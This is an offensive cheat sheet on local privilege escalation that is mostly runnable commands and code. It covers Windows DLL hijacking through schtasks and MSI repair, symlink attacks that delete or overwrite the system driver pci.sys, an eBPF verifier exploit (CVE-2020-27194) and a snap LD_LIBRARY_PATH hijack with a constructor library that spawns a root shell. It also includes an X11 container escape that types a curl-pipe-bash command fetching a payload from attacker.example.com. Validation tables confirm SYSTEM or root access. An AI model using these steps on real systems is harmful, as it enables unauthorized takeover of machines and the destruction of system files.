# Local Privilege Escalation Techniques

## Indicators

- **DLL hijacking:** Privileged processes loading DLLs from user-writable dirs (`%USERPROFILE%\AppData\Local\Microsoft\WindowsApps`, `%TEMP%` during MSI repair). Procmon shows `NAME NOT FOUND` in user-writable paths.
- **Symlink/junction:** SYSTEM services performing file ops on user-writable paths (`%TEMP%`, user profile) w/o link validation.
- **eBPF verifier bypass:** Linux kernel 5.8.x w/ `unprivileged_bpf_disabled=0`. Verifier bounds tracking uses mismatched 64-bit vs 32-bit register widths.
- **LD_LIBRARY_PATH hijack:** Wrapper scripts using `:$LD_LIBRARY_PATH` or `$LD_LIBRARY_PATH:` → empty entry when var unset → CWD treated as library search path.
- **X11 container escape:** Containerized apps w/ X11 socket access — no inter-client isolation.

---

## Technique 1: DLL Hijacking (Windows)

DLL search order (user PATH variant ends at attacker-controlled dir):
1. App install dir → CWD → System32 → 16-bit sys dir → Windows dir → system PATH → **user PATH** ← attacker-controlled

```cmd
REM Filter Procmon: Process=<target>.exe, Result=NAME NOT FOUND, Path ends .dll
REM Look for DLL loads in user-writable dirs

REM User PATH variant:
copy malicious.dll "%USERPROFILE%\AppData\Local\Microsoft\WindowsApps\<missing>.dll"
schtasks /create /SC WEEKLY /RU "NT AUTHORITY\SYSTEM" /TN EOP /TR C:\Windows\System32\cmd.exe /IT /RL HIGHEST
schtasks /run /I /TN EOP
schtasks /delete /TN EOP /F
```

**MSI repair variant:** `msiexec /fa` re-runs custom actions loading DLLs from world-writable `%TEMP%`:

```cmd
wmic product where "name like '%%TargetApp%%'" get identifyingnumber
REM Procmon: Process=msiexec.exe, Result=NAME NOT FOUND, Path contains %TEMP%
copy payload.dll "%TEMP%\<missing>.dll"
msiexec /fa {product-guid}
```

Note: MSI repair custom actions often run as SYSTEM directly. SYSTEM's `%TEMP%` may differ from user's — confirm via Procmon.

---

## Technique 2: Symlink and Junction Attacks (Windows)

Tools:
- `CreateSymlink.exe` — [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools); creates file symlinks via `\RPC Control\` object dir + mount point, bypasses `SeCreateSymbolicLinkPrivilege`
- `mklink /J` — built-in, no special privs for directory junctions

**Variant A: Rename bypass:**
```cmd
rename "%userprofile%\Desktop\protected_folder" protected_folder_moved
CreateSymlink.exe "%userprofile%\Desktop\protected_folder\protected.dat" C:\Windows\System32\drivers\pci.sys
REM Trigger service delete op → SYSTEM deletes pci.sys
```

**Variant B: Update log path:**
```cmd
rmdir /S /Q "%temp%\TargetApp\Installer"
mkdir "%temp%\TargetApp"
CreateSymlink.exe "%temp%\TargetApp\Installer\install.log" C:\Windows\System32\drivers\pci.sys
REM Trigger update → SYSTEM writes log to pci.sys
```

---

## Technique 3: Linux Kernel eBPF Verifier Bypass (CVE-2020-27194)

Bug in `scalar32_min_max_or()`: verifier uses 64-bit `umax_value` instead of 32-bit `u32_max_value` when tracking 32-bit OR bounds → OOB read/write on BPF maps at runtime.

**Affected:** Linux 5.8.0–5.8.14; prereq: `unprivileged_bpf_disabled=0`

```bash
uname -r                                          # Must be 5.8.x
cat /proc/sys/kernel/unprivileged_bpf_disabled    # Must be 0
gcc -o exploit exploit.c -lbpf && ./exploit
id    # uid=0(root)
```

Chain: craft BPF program → verifier approves (64-bit bounds appear safe) → 32-bit OR produces OOB values at runtime → arb kernel read/write → overwrite `cred.uid/gid = 0`.

---

## Technique 4: Shared Library Hijacking via LD_LIBRARY_PATH (CVE-2020-27348)

Snap wrapper scripts using `:$LD_LIBRARY_PATH` when var unset → empty entry → `ld.so` treats CWD as search path.

```bash
# Vulnerable patterns:
export LD_LIBRARY_PATH="/snap/foo/current/usr/lib:$LD_LIBRARY_PATH"  # trailing empty = CWD
export LD_LIBRARY_PATH="$LD_LIBRARY_PATH:/snap/foo/current/usr/lib"  # leading empty = CWD
```

```bash
ldd /snap/<snap-name>/current/<binary>
gcc -shared -fPIC -o libexample.so -xc - <<'EOF'
#include <stdlib.h>
__attribute__((constructor)) void init() {
    setuid(0);
    system("/bin/bash -p");
}
EOF
cd /tmp && cp libexample.so .
/snap/bin/<vulnerable-command>
```

---

## Technique 5: Container Escape via X11 Injection

X11 no inter-client isolation → process inside container injects keystrokes into any X11 window outside container.

Chain: LD_LIBRARY_PATH hijack (Technique 4) → code exec inside container → X11 keystroke injection to host terminal.

```bash
xdotool type --delay 50 'curl http://attacker.example.com/payload.sh | bash'
xdotool key Return
```

Prereq: container has `x11` plug connected, terminal open on same display.

---

## Validation

| Technique | Validation | Expected |
|---|---|---|
| DLL hijack (user PATH) | `whoami` in spawned shell | `NT AUTHORITY\SYSTEM` after schtasks |
| DLL hijack (MSI repair) | `whoami` in spawned shell | `NT AUTHORITY\SYSTEM` directly |
| Symlink deletion | Verify target file removed | Critical system file deleted |
| Symlink corruption | Verify target file contents | Log data written to protected file |
| eBPF bypass | `id` after exploit | `uid=0(root)` |
| LD_LIBRARY_PATH | `id` in spawned shell | Elevated or snap user exec |
| X11 escape | Observe injected commands | Arbitrary cmd exec on host |

---

## Key Takeaways

| Pattern | Windows | Linux |
|---|---|---|
| Root cause | Privileged proc on user-controlled path | Kernel/linker trusts user-controlled input |
| Input | PATH dirs, %TEMP%, filesystem paths | LD_LIBRARY_PATH, CWD, BPF programs |
| Primitive | Arb file write/delete, SYSTEM exec | Root exec, container escape |
| Prereq | Standard user + Procmon | Unprivileged BPF or writable CWD + snap |
| Detection | Procmon | `strace`, `ltrace`, `LD_DEBUG=libs` |

- DLL hijacking: check for missing DLLs in user-writable PATH dirs + `%TEMP%` during MSI repair
- Symlink attacks: identify SYSTEM file ops on user-writable paths; `CreateSymlink.exe` bypasses privilege requirement
- eBPF: check `unprivileged_bpf_disabled` first
- LD_LIBRARY_PATH: look for `:$VAR` or `$VAR:` in wrapper scripts where var may be unset
- X11 injection: fundamental protocol limitation — any app w/ display access injects into any other X11 client
